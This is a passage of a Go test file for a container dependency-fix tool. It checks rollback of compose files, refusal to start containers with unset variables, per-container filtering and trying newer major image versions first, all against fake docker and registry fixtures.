		"failed: svcctl up media exited 1: Error response from daemon: unable to find group render: no matching entries in group file",
		"so " + compose + " was put back from " + bak + " and started again with svcctl up media, it runs example/media:3.22.1@sha256:" + strings.Repeat("a", 64) + " again",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("no %q in\n%s", want, out)
		}
	}
	if strings.Count(w.log(), "svcctl up media\n") != 2 {
		t.Errorf("not started again through the integration:\n%s", w.log())
	}
	if len(w.tweaks) != 0 {
		t.Errorf("a failed switch recorded a tweak: %q", w.tweaks)
	}
	checkEnvUnread(t, env, out, *scripts)
}

// lmice's own component, but its compose file names variables docker
// compose has no value for here: never started by docker compose, so
// never started with them empty.
func TestDepsFixRefusesAComposeFileWithVariablesItHasNoValueFor(t *testing.T) {
	needsPOSIXShell(t)
	w := newFixWorld(t)
	w.write("lm/adapters/media/compose.yaml", "services:\n  media:\n    image: example/media:3.22.1@sha256:"+strings.Repeat("a", 64)+"\n", 0o644)
	w.write("lm/components/media.toml", "id = \"x.media\"\n[bridge]\ninstall = \"adapters/media/mediactl install -y\"\n", 0o644)
	componentsDir = func() string { return filepath.Join(w.dir, "lm", "components") }
	compose := w.write("installed/compose.yaml", "services:\n  media:\n    image: example/media:3.22.1@sha256:"+strings.Repeat("a", 64)+"\n    user: \"${PUID}:${PGID}\"\n", 0o644)
	w.fakeDocker(compose)
	w.registry()
	w.before = DepsReport{Devices: []DepsDevice{{Device: "box", Status: "ok", Findings: []DepsFinding{containerFinding()}}}}
	w.after = w.before
	out, err := w.run("-n")
	if err != cli.ErrPlanned || !strings.Contains(out, "[verify] container media") ||
		!strings.Contains(out, "names variables docker compose has no value for here (PGID, PUID): docker compose up would start it with them empty") {
		t.Fatalf("%v\n%s", err, out)
	}
	w.reads = 0
	out, _ = w.run("-y")
	if strings.Contains(w.log(), " up -d") {
		t.Fatalf("it started the container with variables empty:\n%s", w.log())
	}
	if raw, _ := os.ReadFile(compose); !strings.Contains(string(raw), "3.22.1@") {
		t.Errorf("the compose file changed: %s", raw)
	}
	if !strings.Contains(out, "verified: example/media:3.22.2@") || !strings.Contains(out, "with PGID, PUID given the values its owner starts it with") {
		t.Errorf("%s", out)
	}
}

func TestDepsFixContainerKeepsThatContainersFindingsAlone(t *testing.T) {
	fo := fixOptions{container: "media"}
	in := DepsFinding{Rule: "vulnerability", Container: "media", Fixed: "1.1", Severity: "warn"}
	if !fixWanted(in, fo) {
		t.Error("a warning in the container asked for is wanted, as with --all")
	}
	other := in
	other.Container = "web"
	if fixWanted(other, fo) {
		t.Error("another container's finding is not")
	}
	noFix := in
	noFix.Fixed = ""
	if fixWanted(noFix, fo) {
		t.Error("a finding with no fixed version is not")
	}
	if fixWanted(DepsFinding{Rule: "runtime", Package: "go", Fixed: "1.2", Severity: "warn"}, fo) {
		t.Error("a runtime is not a container's")
	}
	var out strings.Builder
	if err := runDepsFix(cli.Options{}, []string{"--container", "bad name;"}, &out); err == nil || !strings.Contains(err.Error(), "which container") {
		t.Errorf("a name docker does not allow is refused: %v", err)
	}
	if err := runDepsFix(cli.Options{}, []string{"--container", "media", "--runtime", "go"}, &out); err == nil || !strings.Contains(err.Error(), "neither") {
		t.Errorf("--container with --runtime is refused: %v", err)
	}
}

// With --major the later major versions are tried first, newest first, so
// one run reaches the newest major whose build fixes the finding instead
// of stopping at a newer build of the running major.
func TestDepsFixMajorTriesTheNewestMajorFirst(t *testing.T) {
	needsPOSIXShell(t)
	if got := strings.Join(newestPerMajor([]string{"17.0.2", "17.0.1", "16.1.0", "16.0.9", "15.9.0"}, 2), " "); got != "17.0.2 16.1.0" {
		t.Fatalf("newestPerMajor: %q", got)
	}
	w := newFixWorld(t)
	compose := w.write("plugroot/compose.yaml", "services:\n  media:\n    image: example/media:3.22.1@sha256:"+strings.Repeat("a", 64)+"\n", 0o644)
	w.fakeDocker(compose)
	w.registry()
	w.before = DepsReport{Devices: []DepsDevice{{Device: "box", Status: "ok", Findings: []DepsFinding{containerFinding()}}}}
	w.after = w.before
	out, err := w.run("--major", "-n")
	if err != cli.ErrPlanned || !strings.Contains(out, "first the later major versions, newest first: 4.0.0 (--major); then the newest official example/media tag of its major version") {
		t.Fatalf("%v\n%s", err, out)
	}
	w.reads = 0
	out, _ = w.run("--major", "-y")
	if !strings.Contains(out, "verified: example/media:4.0.0@sha256:"+strings.Repeat("b", 64)+" read inside: brotli 1.1.1-r0") {
		t.Fatalf("%s\n%s", out, w.log())
	}
	if log := w.log(); !strings.Contains(log, "docker pull -q example/media:4.0.0") || strings.Contains(log, "docker pull -q example/media:3.22.2") {
		t.Errorf("the newest major was not tried first, or the run went on past it:\n%s", log)
	}
}
